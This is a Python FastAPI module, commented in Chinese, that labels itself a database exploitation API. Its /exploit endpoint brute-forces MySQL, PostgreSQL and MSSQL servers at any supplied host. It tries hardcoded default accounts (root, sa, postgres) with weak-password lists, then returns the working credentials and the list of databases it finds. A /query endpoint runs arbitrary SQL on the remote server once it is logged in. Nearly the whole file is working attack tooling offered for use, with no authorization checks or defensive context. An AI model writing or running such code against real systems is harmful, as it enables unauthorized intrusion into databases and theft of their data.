"""
数据库漏洞利用API (MySQL, PostgreSQL, MSSQL)
"""

from fastapi import APIRouter, HTTPException
from pydantic import BaseModel
from typing import Optional, List
import socket

router = APIRouter(prefix="/api/database", tags=["database"])


class DatabaseExploitRequest(BaseModel):
    host: str
    port: int
    db_type: str  # mysql, postgresql, mssql
    username: Optional[str] = None
    password: Optional[str] = None
    timeout: int = 10


@router.post("/exploit")
async def exploit_database(request: DatabaseExploitRequest):
    """
    利用数据库弱密码漏洞
    """
    try:
        db_type = request.db_type.lower()
        
        if db_type == 'mysql':
            return await exploit_mysql(request)
        elif db_type == 'postgresql':
            return await exploit_postgresql(request)
        elif db_type == 'mssql':
            return await exploit_mssql(request)
        else:
            return {
                "success": False,
                "message": f"不支持的数据库类型: {db_type}"
            }
            
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def exploit_mysql(request: DatabaseExploitRequest):
    """MySQL弱密码攻击"""
    try:
        import pymysql
    except ImportError:
        return {
            "success": False,
            "message": "MySQL攻击需要安装pymysql库: pip install pymysql"
        }
    
    # 如果提供了凭据，直接尝试
    if request.username:
        result = try_mysql_login(
            request.host, 
            request.port, 
            request.username, 
            request.password or '', 
            request.timeout
        )
        if result['success']:
            return result
    
    # 尝试常见弱密码
    users = ['root', 'admin', 'mysql', 'user']
    passwords = ['', 'root', 'admin', '123456', 'password', 'mysql', '12345']
    
    for user in users:
        for pwd in passwords:
            result = try_mysql_login(request.host, request.port, user, pwd, request.timeout)
            if result['success']:
                return result
    
    return {
        "success": False,
        "message": "所有尝试均失败，未找到有效凭据"
    }


async def exploit_postgresql(request: DatabaseExploitRequest):
    """PostgreSQL弱密码攻击"""
    try:
        import psycopg2
    except ImportError:
        return {
            "success": False,
            "message": "PostgreSQL攻击需要安装psycopg2库: pip install psycopg2-binary"
        }
    
    # 如果提供了凭据，直接尝试
    if request.username:
        result = try_postgresql_login(
            request.host, 
            request.port, 
            request.username, 
            request.password or '', 
            request.timeout
        )
        if result['success']:
            return result
    
    # 尝试常见弱密码
    users = ['postgres', 'admin', 'user']
    passwords = ['', 'postgres', 'admin', '123456', 'password', '12345']
    
    for user in users:
        for pwd in passwords:
            result = try_postgresql_login(request.host, request.port, user, pwd, request.timeout)
            if result['success']:
                return result
    
    return {
        "success": False,
        "message": "所有尝试均失败，未找到有效凭据"
    }


async def exploit_mssql(request: DatabaseExploitRequest):
    """MSSQL弱密码攻击"""
    try:
        import pymssql
    except ImportError:
        return {
            "success": False,
            "message": "MSSQL攻击需要安装pymssql库: pip install pymssql"
        }
    
    # 如果提供了凭据，直接尝试
    if request.username:
        result = try_mssql_login(
            request.host, 
            request.port, 
            request.username, 
            request.password or '', 
            request.timeout
        )
        if result['success']:
            return result
    
    # 尝试常见弱密码
    users = ['sa', 'admin', 'user']
    passwords = ['', 'sa', 'admin', '123456', 'password', '12345']
    
    for user in users:
        for pwd in passwords:
            result = try_mssql_login(request.host, request.port, user, pwd, request.timeout)
            if result['success']:
                return result
    
    return {
        "success": False,
        "message": "所有尝试均失败，未找到有效凭据"
    }


def try_mysql_login(host: str, port: int, username: str, password: str, timeout: int = 10):
    """尝试MySQL登录"""
    try:
        import pymysql
        
        conn = pymysql.connect(
            host=host,
            port=port,
            user=username,
            password=password,
            connect_timeout=timeout
        )
        
        # 获取数据库信息
        cursor = conn.cursor()
        cursor.execute("SELECT VERSION()")
        version = cursor.fetchone()[0]
        
        cursor.execute("SHOW DATABASES")
        databases = [row[0] for row in cursor.fetchall()]
        
        conn.close()
        
        return {
            "success": True,
            "credentials": {
                "username": username,
                "password": password or "(空)"
            },
            "version": version,
            "databases": databases[:10],  # 最多返回10个数据库
            "message": f"MySQL登录成功! 发现 {len(databases)} 个数据库"
        }
        
    except Exception as e:
        return {"success": False, "error": str(e)}


def try_postgresql_login(host: str, port: int, username: str, password: str, timeout: int = 10):
    """尝试PostgreSQL登录"""
    try:
        import psycopg2
        
        conn = psycopg2.connect(
            host=host,
            port=port,
            user=username,
            password=password,
            connect_timeout=timeout
        )
        
        # 获取数据库信息
        cursor = conn.cursor()
        cursor.execute("SELECT version()")
        version = cursor.fetchone()[0]
        
        cursor.execute("SELECT datname FROM pg_database WHERE datistemplate = false")
        databases = [row[0] for row in cursor.fetchall()]
        
        conn.close()
        
        return {
            "success": True,
            "credentials": {
                "username": username,
                "password": password or "(空)"
            },
            "version": version,
            "databases": databases[:10],
            "message": f"PostgreSQL登录成功! 发现 {len(databases)} 个数据库"
        }
        
    except Exception as e:
        return {"success": False, "error": str(e)}


def try_mssql_login(host: str, port: int, username: str, password: str, timeout: int = 10):
    """尝试MSSQL登录"""
    try:
        import pymssql
        
        conn = pymssql.connect(
            server=host,
            port=port,
            user=username,
            password=password,
            timeout=timeout,
            login_timeout=timeout
        )
        
        # 获取数据库信息
        cursor = conn.cursor()
        cursor.execute("SELECT @@VERSION")
        version = cursor.fetchone()[0]
        
        cursor.execute("SELECT name FROM sys.databases")
        databases = [row[0] for row in cursor.fetchall()]
        
        conn.close()
        
        return {
            "success": True,
            "credentials": {
                "username": username,
                "password": password or "(空)"
            },
            "version": version,
            "databases": databases[:10],
            "message": f"MSSQL登录成功! 发现 {len(databases)} 个数据库"
        }
        
    except Exception as e:
        return {"success": False, "error": str(e)}


def register_database_routes(app):
    """注册数据库API路由"""
    app.include_router(router)
    print("✅ [STARTUP] 数据库漏洞利用API注册成功")



class DatabaseQueryRequest(BaseModel):
    host: str
    port: int
    db_type: str  # mysql, postgresql, mssql
    username: str
    password: str
    query: str
    timeout: int = 10


@router.post("/query")
async def query_database(request: DatabaseQueryRequest):
    """
    执行数据库查询
    """
    try:
        db_type = request.db_type.lower()
        
        if db_type == 'mysql':
            return await query_mysql(request)
        elif db_type == 'postgresql':
            return await query_postgresql(request)
        elif db_type == 'mssql':
            return await query_mssql(request)
        else:
            return {
                "success": False,
                "message": f"不支持的数据库类型: {db_type}"
            }
            
    except Exception as e:
        raise HTTPException(status_code=500, detail=str(e))


async def query_mysql(request: DatabaseQueryRequest):
    """执行MySQL查询"""
    try:
        import pymysql
    except ImportError:
        return {
            "success": False,
            "message": "MySQL查询需要安装pymysql库: pip install pymysql"
        }
    
    try:
        conn = pymysql.connect(
            host=request.host,
            port=request.port,
            user=request.username,
            password=request.password,
            connect_timeout=request.timeout
        )
        
        cursor = conn.cursor(pymysql.cursors.DictCursor)
        
        # 执行查询
        cursor.execute(request.query)
        
        # 获取结果
        rows = cursor.fetchall()
        
        conn.close()
        
        return {
            "success": True,
            "rows": rows,
            "row_count": len(rows)
        }
        
    except Exception as e:
        return {
            "success": False,
            "error": str(e)
        }


async def query_postgresql(request: DatabaseQueryRequest):
    """执行PostgreSQL查询"""
    try:
        import psycopg2
        import psycopg2.extras
    except ImportError:
        return {
            "success": False,
            "message": "PostgreSQL查询需要安装psycopg2库: pip install psycopg2-binary"
        }
    
    try:
        conn = psycopg2.connect(
            host=request.host,
            port=request.port,
            user=request.username,
            password=request.password,
            connect_timeout=request.timeout
        )
        
        cursor = conn.cursor(cursor_factory=psycopg2.extras.RealDictCursor)
        
        # 执行查询
        cursor.execute(request.query)
        
        # 获取结果
        rows = cursor.fetchall()
        
        conn.close()
        
        return {
            "success": True,
            "rows": [dict(row) for row in rows],
            "row_count": len(rows)
        }
        
    except Exception as e:
        return {
            "success": False,
            "error": str(e)
        }


async def query_mssql(request: DatabaseQueryRequest):
    """执行MSSQL查询"""
    try:
        import pymssql
    except ImportError:
        return {
            "success": False,
            "message": "MSSQL查询需要安装pymssql库: pip install pymssql"
        }
    
    try:
        conn = pymssql.connect(
            server=request.host,
            port=request.port,
            user=request.username,
            password=request.password,
            timeout=request.timeout,
            login_timeout=request.timeout
        )
        
        cursor = conn.cursor(as_dict=True)
        
        # 执行查询
        cursor.execute(request.query)
        
        # 获取结果
        rows = cursor.fetchall()
        
        conn.close()
        
        return {
            "success": True,
            "rows": rows,
            "row_count": len(rows)
        }
        
    except Exception as e:
        return {
            "success": False,
            "error": str(e)
        }
